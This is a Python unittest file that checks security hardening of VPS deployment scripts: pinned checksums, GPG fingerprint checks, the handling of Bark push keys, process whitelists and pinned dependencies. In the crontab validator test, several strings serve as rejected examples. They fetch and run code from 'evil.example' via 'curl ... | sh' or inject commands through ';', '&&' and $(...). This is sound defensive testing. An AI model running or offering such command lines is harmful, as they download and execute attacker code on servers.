"""S6 安全修复的跨脚本测试：xray/nginx-auto-update/dd_security/
vps_security_guard/deploy.sh/requirements/dependabot/SECURITY.md
与两份流量看门狗的去 shell 化。

只做静态断言 + 轻量函数级验证，不跑真实部署。
"""
import importlib.util
import os
import re
import subprocess
import sys
import unittest
from unittest.mock import MagicMock, patch

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCRIPTS = os.path.join(REPO, "scripts")


def read(rel):
    with open(os.path.join(REPO, rel), encoding="utf-8") as f:
        return f.read()


def code_only(text):
    """去掉模块 docstring 与整行注释后的代码文本（断言只查代码）。"""
    parts = text.split('"""', 2)
    if len(parts) == 3:
        text = parts[0] + parts[2]
    return "\n".join(
        ln for ln in text.splitlines()
        if not ln.strip().startswith("#"))


def load_py(rel, name):
    spec = importlib.util.spec_from_file_location(
        name, os.path.join(REPO, rel))
    mod = importlib.util.module_from_spec(spec)
    with patch("subprocess.run") as mr:
        mr.return_value = MagicMock(
            returncode=0,
            stdout="default via 10.0.0.1 dev eth0\n", stderr="")
        spec.loader.exec_module(mod)
    return mod


class TestXrayAutoUpdate(unittest.TestCase):
    def setUp(self):
        self.text = read("scripts/xray-auto-update.sh")

    def test_bash_syntax_ok(self):
        r = subprocess.run(["bash", "-n",
                            os.path.join(SCRIPTS, "xray-auto-update.sh")],
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_pinned_version_and_sha(self):
        self.assertIn('XRAY_VERSION="v26.11.9"', self.text)
        self.assertIn(
            'XRAY_SHA256_AMD64="b651f7e1d9966ee2c1b1ee1bf8b52c72771824d3065dce96bbc8bcc19ed95f82"',
            self.text)
        self.assertIn(
            'XRAY_SHA256_ARM64="64ed6858982a7f5eb85d88b811089063bd4f17561f4c8f44e0f1dc8e6f6430be"',
            self.text)
        self.assertIn("sha256sum -c -", self.text)

    def test_no_curl_pipe_bash(self):
        code = code_only(self.text)
        self.assertIsNone(re.search(r"\|\s*(bash|sh|dash)\b", code))
        self.assertIn("mktemp -d", self.text)

    def test_backup_and_rollback(self):
        self.assertIn(".bak.", self.text)
        self.assertIn("SHA256 校验失败", self.text)
        # 校验失败在解压/安装之前就中止。
        self.assertLess(self.text.find("sha256sum -c -"),
                        self.text.find("unzip"))


class TestNginxAutoUpdate(unittest.TestCase):
    def setUp(self):
        self.text = read("scripts/nginx-auto-update.sh")

    def test_bash_syntax_ok(self):
        r = subprocess.run(["bash", "-n",
                            os.path.join(SCRIPTS, "nginx-auto-update.sh")],
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_key_fingerprint_checked_before_keyring(self):
        self.assertIn("573BFD6B3D8FBC641079A6ABABF5BD827BD9BF62",
                      self.text)
        self.assertIn("8540A6F18833A80E9C1653A42FD21310B49F6B46",
                      self.text)
        self.assertIn("9E9BE90EACBCDE69FE9B204CBCDCD8A38D88A2B3",
                      self.text)
        self.assertIn("gpg --batch --show-keys --with-colons", self.text)
        self.assertIn("指纹不符", self.text)
        self.assertLess(self.text.find("指纹不符"),
                        self.text.find("--dearmor"))
        self.assertIn("mktemp", self.text)


class TestDdSecurity(unittest.TestCase):
    def setUp(self):
        self.text = read("scripts/dd_security.sh")

    def test_bash_syntax_ok(self):
        r = subprocess.run(["bash", "-n",
                            os.path.join(SCRIPTS, "dd_security.sh")],
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_waits_for_apt_lock(self):
        self.assertIn("wait_for_apt()", self.text)
        self.assertIn("wait_for_apt || true", self.text)

    def test_fail2ban_banaction_dynamic(self):
        self.assertIn("banaction", self.text)
        self.assertIn("ufw", self.text)
        self.assertIn("iptables-multiport", self.text)

    def test_unattended_upgrades_dedups(self):
        self.assertIn("grep -qF", self.text)

    def test_rkhunter_check_before_propupd(self):
        self.assertIn("--check --skip-keypress --report-warnings-only",
                      self.text)
        self.assertIn("rkhunter-pre-propupd.log", self.text)
        check_at = self.text.find("--check --skip-keypress")
        self.assertGreater(
            self.text.find("--propupd", check_at), check_at,
            "--check 必须在 --propupd 之前跑")


class TestVpsSecurityGuard(unittest.TestCase):
    def setUp(self):
        self.text = read("scripts/vps_security_guard.sh")

    def test_bash_syntax_ok(self):
        r = subprocess.run(["bash", "-n",
                            os.path.join(SCRIPTS, "vps_security_guard.sh")],
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_bark_key_in_post_body_not_url(self):
        # Bark 服务端默认官方地址，推送走 ${BARK_SERVER%/}/push。
        self.assertIn('BARK_SERVER="https://api.day.app"', self.text)
        self.assertIn('"${BARK_SERVER%/}/push"', self.text)
        self.assertIn('\\"device_key\\":\\"$BARK_KEY\\"', self.text)
        self.assertIn("--data @-", self.text)
        self.assertNotIn("api.day.app/$BARK_KEY", self.text)
        self.assertNotIn("--data-urlencode", self.text)

    def test_bark_key_from_shared_guard_config(self):
        # P2-21：Bark Key 只读流量看门狗的同一份配置
        # /root/.traffic_guard_bark，不再从别的脚本文件里 grep 抠。
        self.assertIn('/root/.traffic_guard_bark', self.text)
        self.assertIn("'^BARK_KEY='", self.text)
        self.assertNotIn("auto_limit.sh", self.text)
        self.assertNotIn("oracle_traffic_ultimate", self.text)
        self.assertNotIn("grep -m1 -o 'BARK_KEY", self.text)
        # 找不到即明确告警。
        self.assertIn("Bark 设备 Key 未配置", self.text)

    def test_bark_key_read_live_from_config_file(self):
        # 真跑 Bark Key 读取段：配了文件的读到 Key，没配的明确告警。
        import tempfile as _tf
        head = self.text.split("# ---------- 工具函数 ----------")[0]
        with _tf.TemporaryDirectory() as tmp:
            conf = os.path.join(tmp, "bark.conf")
            with open(conf, "w", encoding="utf-8") as f:
                f.write("BARK_KEY=test-device-key\n"
                        "BARK_SERVER=https://bark.example.com\n")
            env = dict(os.environ,
                       SECURITY_GUARD_BARK_CONFIG_FILE=conf,
                       SECURITY_GUARD_STATE_DIR=os.path.join(tmp, "state"),
                       SECURITY_GUARD_BASELINE_DIR=os.path.join(
                           tmp, "baseline"))
            out = subprocess.run(
                ["bash", "-c",
                 head + '\necho "KEY=$BARK_KEY SERVER=$BARK_SERVER"\n'],
                capture_output=True, text=True, cwd=REPO, env=env)
            self.assertIn("KEY=test-device-key", out.stdout, out.stderr)
            self.assertIn("SERVER=https://bark.example.com", out.stdout)
            # 无配置文件：Key 为空且有明确告警。
            env = dict(os.environ,
                       SECURITY_GUARD_BARK_CONFIG_FILE=os.path.join(
                           tmp, "no-such.conf"),
                       SECURITY_GUARD_STATE_DIR=os.path.join(tmp, "state"),
                       SECURITY_GUARD_BASELINE_DIR=os.path.join(
                           tmp, "baseline"))
            out = subprocess.run(
                ["bash", "-c",
                 head + '\necho "KEY=$BARK_KEY"\n'],
                capture_output=True, text=True, cwd=REPO, env=env)
            self.assertIn("KEY=", out.stdout)
            self.assertIn("Bark 设备 Key 未配置", out.stderr)

    def test_cpu_whitelist_anchored(self):
        self.assertIn("is_whitelisted_comm()", self.text)
        # 旧的宽松 glob 必须消失。
        self.assertNotIn("kworker*", self.text)
        self.assertNotIn("rcu*", self.text)
        self.assertNotIn("systemd-*", self.text)
        self.assertIn("kworker|ksoftirqd|migration|watchdog", self.text)

    def test_persistence_logs_notifies_and_gates_adoption(self):
        self.assertIn("is_known_good_line()", self.text)
        self.assertIn("persist_changes.log", self.text)
        self.assertIn("adoptable", self.text)
        self.assertIn("持久化变化待确认", self.text)
        self.assertIn("持久化变化已自动采纳", self.text)

    def test_whitelist_function_behaviour(self):
        out = subprocess.run(
            ["bash", "-c",
             'source <(sed -n "/^is_whitelisted_comm/,/^}/p" '
             'scripts/vps_security_guard.sh); '
             'for c in kworker/0:1H ksoftirqd/0 rcu_gp kthreadd xray; do '
             'is_whitelisted_comm "$c" || echo "FAIL:$c"; done; '
             'for c in kworker-evil rcu-malware xmrig; do '
             'is_whitelisted_comm "$c" && echo "FAIL:$c"; done; '
             'echo DONE'],
            capture_output=True, text=True, cwd=REPO)
        self.assertEqual(out.stdout.strip(), "DONE", out.stdout + out.stderr)

    def test_known_good_line_behaviour(self):
        out = subprocess.run(
            ["bash", "-c",
             'source <(sed -n "/^is_known_good_line/,/^}/p" '
             'scripts/vps_security_guard.sh); '
             'is_known_good_line "*/10 * * * * root /usr/local/bin/oracle_traffic_guard.py check" || echo FAIL1; '
             'is_known_good_line "*/10 * * * * root /tmp/oracle_traffic_guard.py check" && echo FAIL2; '
             'is_known_good_line "*/10 * * * * root curl http://evil.example/x | sh" && echo FAIL3; '
             # Gemini 批 5（低）：自家合法重定向行仍放行。
             'is_known_good_line "*/10 * * * * /usr/local/bin/vps_security_guard.sh >> /var/log/vps_security_guard.log 2>&1" || echo FAIL4; '
             'is_known_good_line "0 3 * * 0 /usr/local/bin/vps_security_guard.sh --rkhunter >> /var/log/vps_security_guard_rkhunter.log 2>&1" || echo FAIL5; '
             # Gemini 批 5（低）：已知工具名后追加注入一律拒绝（模板尾部元字符检查）。
             'is_known_good_line "*/10 * * * * root /usr/local/bin/vnstat --x; curl http://evil.example/x | sh" && echo FAIL6; '
             'is_known_good_line "*/10 * * * * root /usr/local/bin/vnstat && curl http://evil.example/x" && echo FAIL7; '
             # 注意：FAIL8 的 $(...) 须写成 \$(...)，否则 bash -c 在传参时就
             # 把它当命令替换执行掉，测不到模板本身。
             'is_known_good_line "*/10 * * * * root /usr/local/bin/vnstat \\$(curl http://evil.example/x)" && echo FAIL8; '
             'is_known_good_line "/usr/local/bin/vnstat | sh" && echo FAIL9; '
             'is_known_good_line "*/10 * * * * root /usr/local/bin/vnstat > /tmp/x" && echo FAIL10; '
             'echo DONE'],
            capture_output=True, text=True, cwd=REPO)
        self.assertEqual(out.stdout.strip(), "DONE", out.stdout + out.stderr)


class TestDeployScript(unittest.TestCase):
    def setUp(self):
        self.text = read("scripts/deploy.sh")

    def test_bash_syntax_ok(self):
        r = subprocess.run(["bash", "-n",
                            os.path.join(SCRIPTS, "deploy.sh")],
                           capture_output=True, text=True)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_repo_url_real(self):
        self.assertIn('REPO_URL="https://github.com/jimu2000/M_Bot.git"',
                      self.text)

    def test_port_range(self):
        self.assertIn("validate_port()", self.text)
        self.assertIn("65535", self.text)


class TestRequirements(unittest.TestCase):
    def setUp(self):
        self.text = read("requirements.txt")

    def test_floors_raised(self):
        self.assertIn("jinja2==3.1.6", self.text)
        self.assertIn("paramiko==5.1.0", self.text)
        self.assertIn("python-multipart==0.0.34", self.text)

    def test_direct_deps_pinned(self):
        for pkg in ("oci==2.193.0", "fastapi==0.165.0",
                    "uvicorn==0.55.0", "websockets==17.4",
                    "httpx==0.28.1", "APScheduler==3.11.3",
                    "Pillow==13.0.0", "cryptography==51.0.0",
                    "segno==1.6.6", "python-telegram-bot[job-queue]==22.8"):
            self.assertIn(pkg, self.text, pkg)

    def test_direct_imports_declared_explicitly(self):
        self.assertIn("pydantic==2.14.4", self.text)
        self.assertIn("starlette==1.10.0", self.text)
        self.assertIn("MarkupSafe==3.0.4", self.text)

    def test_oci_cli_pinned(self):
        self.assertIn("oci-cli==3.97.1", self.text)

    def test_no_floating_direct_deps(self):
        # 直接依赖不许再用 >= 浮动（注释行除外）。
        for line in self.text.splitlines():
            s = line.strip()
            if not s or s.startswith("#"):
                continue
            pkg = s.split()[0]
            self.assertNotIn(">=", pkg, f"直接依赖仍在浮动：{line}")


class TestDependabotAndSecurityMd(unittest.TestCase):
    def test_dependabot_exists(self):
        path = os.path.join(REPO, ".github", "dependabot.yml")
        self.assertTrue(os.path.isfile(path))
        text = read(".github/dependabot.yml")
        self.assertIn('package-ecosystem: "pip"', text)
        self.assertIn('package-ecosystem: "github-actions"', text)
        self.assertIn("weekly", text)

    def test_security_md_exists(self):
        self.assertTrue(os.path.isfile(os.path.join(REPO, "SECURITY.md")))
        text = read("SECURITY.md")
        self.assertIn("Reporting a Vulnerability", text)
        self.assertIn("MBOT_PINNED_TAG", text)
        self.assertIn("SHA256", text)


class TestTrafficGuardBarkPush(unittest.TestCase):
    def setUp(self):
        self.text = read("scripts/oracle_traffic_guard.py")

    def test_bark_push_json_body(self):
        self.assertIn("/push", self.text)
        self.assertIn('"device_key"', self.text)
        self.assertNotIn("api.day.app/$BARK_KEY", self.text)

    def test_geo_https(self):
        self.assertIn("https://api.ip.sb/geoip/", self.text)
        self.assertIn("https://ipwho.is/", self.text)
        # 注释/docstring 里可提及旧接口，但代码里不得再有它的 URL 字面量。
        self.assertIsNone(re.search(r"""["']http://ip-api\.com""",
                                    self.text))


if __name__ == "__main__":
    unittest.main()
